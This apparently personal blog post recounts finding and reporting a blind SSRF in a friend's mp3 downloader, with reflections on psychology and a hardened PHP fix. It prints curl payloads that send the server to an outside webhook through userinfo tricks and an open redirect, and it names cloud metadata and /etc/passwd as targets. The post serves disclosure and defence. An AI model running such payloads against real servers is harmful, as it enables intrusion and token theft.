---
title: "An SSRF between friends, or the psychology of an overly trusting server"
description: "How a slightly twisted URL turned my friend's server into a travel agent, and what human psychology has to do with it."
lang: en
ref: ssrf-entre-amis
permalink: /en/posts/ssrf-entre-amis/
date: 2026-12-19 20:00:00 +0100
tags: [ssrf, web, psychology]
---

On the evening of November 30, I was listening to music. Or trying to. My YouTube to mp3 site was not answering the way it usually did. A little service run by a friend. The kind of thing you use without thinking: it spits out a file, you close the tab.

But I'm curious. I poke around, I watch the requests going out, and I spot a form that sends a full URL. The site takes it, fetches the video on the server side, and hands me an mp3. A `url=` parameter, a POST, a slightly odd route.

And there, my brain stops. *Why does the site need my URL?*

Loewenstein's information gap theory (1994) says something very simple: curiosity is not a desire, it's a lack. The brain hates knowing a piece is missing, and it will spend a disproportionate amount of energy to fill the hole. Me, I just wanted to listen to music. From the moment I saw that parameter, I wasn't listening to anything anymore.

## The webhook test

A webhook is the oldest tool in the world: a URL that logs every visit. A mailbox with a camera. If someone comes knocking, you get the time, and your visitor's IP.

I open one, craft the request, send it:

```bash
curl -i -X POST https://<the-site>/<endpoint> \
  --data-urlencode "url=https://www.youtube.com@webhook.site/<my-id>/test" \
  --data "format=mp3&lang=fr&subscribed=false"
```

The trick lives in the URL: `https://www.youtube.com@webhook.site/<my-id>/test`.

In a URL, everything before the `@` is a username, the *userinfo*. The host is what comes after. So the server never called YouTube. It called my webhook, on its own two feet, with its own IP. And on the dashboard, a request showed up.

![What the filter sees, and what the server actually sees]({{ '/assets/img/ssrf-userinfo-en.gif' | relative_url }})

A few minutes later, I sent the curl to my friend. With the PortSwigger link and a "just telling you so you can fix it, have a good evening".

## SSRF, the short version

The name is scary: *Server-Side Request Forgery*. In reality it's dead simple. Your browser cannot reach `localhost` on your friend's machine, nor his internal network. The server can. And when that server agrees to make the request you ask for, you're borrowing its access card.

That's all an SSRF is: the server becomes your legs on the inside. You don't break the door down, you hand a note to the guard who has the badge.

![Diagram: the server, the filter and the trusted zone]({{ '/assets/img/ssrf-cover-en.png' | relative_url }})

The real question is where your legs end up. The server sits in the internal network, behind the firewall, where the things nobody asks a password for live, because "it's internal":

- admin panels on `localhost` that never needed a login;
- databases and caches exposed on the local network;
- internal APIs that trust the source IP;
- and the cloud treasure: `169.254.169.254`, the metadata service. On a slightly old instance config, it hands out IAM access tokens. With an SSRF, those tokens can walk out.

What interests me here isn't the list, it's the mental mechanism behind it. A firewall is a bouncer: it checks those coming from the outside. The server carries a badge. And we humans do exactly the same: in-group bias, that reflex that treats as trustworthy whatever comes from "us". The network trusts its inside, the server trusts a string of characters, and we trust whatever looks like a familiar name.

An SSRF is social-engineering-style trust manipulation, applied to a machine.

## The psychology of the confession

Then comes the moment to send the thing. 5:58 pm, I hesitate for a second. Not about legality, about the relationship: how is my friend going to take it?

Because a bug report is a judgment disguised as a gift. You tell someone that the thing they built over months has a hole in it. The recipient's brain goes on the defensive before it has even finished reading.

So I wrapped it the friend way: the curl, the link, the sentence saying it's to help. Zero judgment, zero data taken, a minimal PoC that just says "your servers are hitting my webhook". The proof is the webhook. No screenshot needed.

He replies at 11:29 pm:

> **the dev, Nov 30, 11:29 pm** *(translated from French)*
>
> yo bro! I'm good, you? woow nice catch, that's probably been there for a while… I put a control function in, if you ever reuse the site don't hesitate to tell me! thanks a lot man

Honestly, model reaction: he says thanks, takes it seriously, fixes it, and tells me to reach out again if needed. Nothing to add. What stuck with me was about me, not him: when you fix something late, cold, after the surprise, you do the best you can with what you have. I haven't always re-read the whole chain before saying "done, fixed" either.

The marker I've kept since: when my brain thinks "that should be enough", that's the moment to test. That's optimism bias, the one that makes us believe a fix holds because we put it there. It's so universal I'd rather use it as an alarm bell than call it a flaw. And the door he left open, "tell me if you ever reuse it", is exactly how a fix holds over time.

![Autopsy of my brain at 11:29 pm]({{ '/assets/img/ssrf-brain-en.png' | relative_url }})

And at 11:29 pm, my curiosity didn't go out either. It moved: "if it's been there for months, is it still there?". I woke up the next morning with a single question in my head.

## The next morning, 8:47 am

I try again. The filter blocks direct IPs, `127.0.0.1` and friends. Clean. I go more indirect:

```bash
curl -X POST https://<the-site>/<endpoint> \
  --data-urlencode "url=https://<allowed-domain>/away.php?to=https://webhook.site/<my-id>/bypass" \
  --data "format=mp3&lang=fr&subscribed=false"
```

The domain is in the allowlist, so the filter is happy. Except `away.php` is an open redirect: the allowed site answers "302, go look over there", and over there is my webhook.

The server followed. Request received.

![Animated diagram: bypassing through an open redirect]({{ '/assets/img/ssrf-redirect-en.gif' | relative_url }})

What that tells us: the filter validates the URL at submit time, but the HTTP client picks where to go at request time. Two moments, two readings of the same string. That's the old TOCTOU (time of check, time of use), redirect edition.

The allowlist checked the passport at boarding. Nobody looked at where the plane was landing.

And to be honest, that's what's called a blind SSRF: you don't read the response, you just see the server come knocking. It's a stretch, as my message back then said. But it's real, and it's enough for proof.

## How far I went

After that, I wanted to see if we could read internal files, like `file:///etc/passwd`. Nope. The WAF is aggressive, exotic schemes don't get through, and neither does the rest. I told my friend all of this the same day, you saw the dialogue above.

This is the moment to talk about ethics. Or rather about what builds it: trust.

On a friend's site, I didn't ask for permission before testing. That's a grey area, and I'm saying it because it's the real psychological knot of this story. A test without authorization is still a test without authorization. What limited the damage is three things: I took nothing out, I stopped at the proof (a webhook that beeps), and I told the whole story while closing the door behind me, fix included.

The thrill of discovery isn't worth the right to rummage through someone else's house. What separates the researcher from the intruder isn't what they find, it's what they do with it.

And there's the other side: the right to stop. My curiosity could have pushed me to insist, to bring out the heavy tools, to "just check whether". It turned around. Not out of fear. Out of respect.

## How to fix it properly

My friend said he'd reinforce it when he gets a moment. Here's what I suggested to him, and what I'd repeat to anyone:

1. **Don't accept a URL at all, when you can.** The strongest option: accept a video identifier and rebuild the URL on the server side. What you don't let in, you don't have to filter.
2. **Strict allowlist, not a denylist.** `https` scheme, exact host from a finite list, allowed port. No `contains('youtube.com')`. A denylist gets bypassed with encodings, IP variants, subdomains.
3. **Resolve it yourself, once, and pin it.** Check that every resolved IP is public, then make the request to that exact IP while keeping the right `Host` and SNI. Otherwise DNS is re-resolved between check and request: DNS rebinding, another TOCTOU.
4. **Don't follow redirects blindly.** Either cut them (`CURLOPT_FOLLOWLOCATION = false`), or re-validate every `Location` as a new URL, three hops maximum.
5. **Restrict schemes.** `https` only. `file://`, `gopher://`, `dict://`, `ftp://` have no business being reachable from a downloader.
6. **Filter the egress.** The downloader has no reason to reach the internal network or `169.254.169.254`. An egress proxy with an allowlist, plus IMDSv2 on the cloud side.
7. **Don't send raw responses back to the client.** The less you leak, the less a blind SSRF can turn into an SSRF that reads everything for you.

In PHP, the "what I wish I'd seen in the patch" version looks like this:

```php
<?php
// The host must be in a strict allowlist, nothing else gets through.
$allowed = ['www.youtube.com', 'youtu.be', 'm.youtube.com'];

function assert_safe_url(string $url): array {
    global $allowed;
    $p = parse_url($url);
    $host = strtolower($p['host'] ?? '');

    if (($p['scheme'] ?? '') !== 'https') throw new RuntimeException('scheme refused');
    if (isset($p['user']) || isset($p['pass'])) throw new RuntimeException('userinfo refused');
    if (!in_array($host, $allowed, true)) throw new RuntimeException('host refused');

    $ips = gethostbynamel($host);  // + AAAA via dns_get_record in real life
    if (!$ips) throw new RuntimeException('silent DNS');
    foreach ($ips as $ip) {
        if (!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
            throw new RuntimeException('non-public IP refused');
        }
    }
    return [$host, $ips[0]];
}

[$host, $ip] = assert_safe_url($_POST['url']);

$ch = curl_init($_POST['url']);
curl_setopt_array($ch, [
    CURLOPT_RESOLVE       => ["$host:443:$ip"],  // pin the validated IP (SNI + Host stay correct)
    CURLOPT_FOLLOWLOCATION => false,             // no sneaky redirects
    CURLOPT_PROTOCOLS      => CURLPROTO_HTTPS,   // https only
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 10,
]);
```

And if you really need to follow redirects, you don't let cURL do it: you read the `Location` header, call `assert_safe_url` on it, and start over, three times max.

## What's left

My friend didn't take it badly. He checked, he fixed, he restarted the conversation with a "you good?". We didn't talk about the bug after that, we talked about everything and nothing. It was the best possible reaction, and I thank him if he ever reads these lines.

What I take from this story isn't a vulnerability. It's a lesson in applied psychology: security isn't about malice, it's about misplaced trust.

The server isn't mean. It's obedient. It has no bad intentions. It just learned to trust whatever it's told inside a URL.

A reported bug is a gift you give someone. Saying it at the right time, with the right words, is the wrapping paper. And receiving that gift without getting on your high horse is maybe the harder half.

Next time you see a field that takes a URL, ask yourself one question: where does this actually end up? And next time a friend sends you a curl on a Sunday night, take it for what it is: a hand held out. Shake it, fix it together, and thank them. A bug is meant to be shared. That's how it gets smaller.

**Further reading**

- [PortSwigger: Server-side request forgery](https://portswigger.net/web-security/ssrf)
- [OWASP Top 10:2021, A10: SSRF](https://owasp.org/Top10/en/A10_2021-Server-Side_Request_Forgery_(SSRF))
- [OWASP Cheat Sheet: SSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN: Server-Side Request Forgery (SSRF)](https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/SSRF)
- [CWE-918: Server-Side Request Forgery](https://cwe.mitre.org/data/definitions/918.html)
- [ANSSI: Recommandations pour la mise en œuvre d'un site web (glossary, PDF, FR)](https://messervices.cyber.gouv.fr/documents-guides/anssi-guide-recommandations_mise_en_oeuvre_site_web_maitriser_standards_securite_cote_navigateur-v2.0.pdf)
- [Loewenstein (1994), The Psychology of Curiosity](https://doi.org/10.1037/0033-2909.116.1.75)
- [Optimism bias (Wikipedia)](https://en.wikipedia.org/wiki/Optimism_bias)
